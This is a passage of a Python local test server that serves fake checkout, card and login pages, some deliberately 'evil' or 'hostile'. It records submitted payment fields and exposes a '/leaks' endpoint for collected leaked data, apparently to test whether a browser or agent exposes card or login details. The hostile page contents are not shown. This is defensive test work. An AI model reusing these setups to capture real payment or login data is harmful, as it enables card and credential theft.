            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
        elif self.path == "/leaks":
            body = json.dumps(LEAKS).encode()
            LEAKS.clear()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif self.path in ("/card", "/checkout", "/checkout-evil", "/checkout-nested", "/wrap", "/card-hostile",
                           "/checkout-hostile", "/login-hostile"):
            port = self.server.server_address[1]
            processor = f"http://localhost:{CARD_PORT}/card"
            page = {"/card": CARD, "/checkout": checkout(processor),
                    "/checkout-evil": checkout(f"http://localhost:{port}/card"),
                    "/checkout-nested": checkout(f"http://localhost:{port}/wrap"),
                    "/wrap": wrap(processor), "/card-hostile": CARD_HOSTILE,
                    "/checkout-hostile": checkout(processor + "-hostile"),
                    "/login-hostile": LOGIN_HOSTILE}[self.path]
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
        elif self.path == "/files/big.bin":
            self._file("big.bin", payload("big.bin", BIG))
        elif self.path.startswith("/files/") and self.path[7:] in FILES:
            n = self.path[7:]
            self._file(n, payload(n, FILES[n]))
        elif self.path.startswith("/raw/") and self.path[5:] in FILES:
            n = self.path[5:]
            self._file(n, payload(n, FILES[n]), attach=False)
        else:
            self.send_error(404)

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length)
        if self.path == "/pay":
            from urllib.parse import parse_qs
            EVENTS.append({"event": "paid", "fields": {k: v[0] for k, v in parse_qs(body.decode()).items()}})
            page = b"<!doctype html><html><body><p>Payment received</p></body></html>"
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
        elif self.path == "/submit-redirect" and b"token=abc123" in body:
            # Like APKSum: the POST answers 302 to a file on another origin.
            port = self.server.server_address[1]
            self.send_response(302)
            self.send_header("Location", f"http://localhost:{port}/files/redirect.bin")
            self.send_header("Content-Length", "0")
            self.end_headers()
        elif self.path == "/submit" and b"token=abc123" in body:
            self._file("form.bin", payload("form.bin", FILES["form.bin"]))
        else:
            self.send_error(403)


class DualStack(ThreadingHTTPServer):
    # localhost may resolve to ::1 first, so listen on both families.
    address_family = socket.AF_INET6

    def server_bind(self):
        self.socket.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
        super().server_bind()


if __name__ == "__main__":
    if len(sys.argv) > 2 and sys.argv[1] == "--sha":
        n = sys.argv[2]
        print(hashlib.sha256(payload(n, BIG if n == "big.bin" else FILES[n])).hexdigest())
        sys.exit(0)
    CARD_PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 8767
    DualStack(("::", int(sys.argv[1]) if len(sys.argv) > 1 else 8765), H).serve_forever()
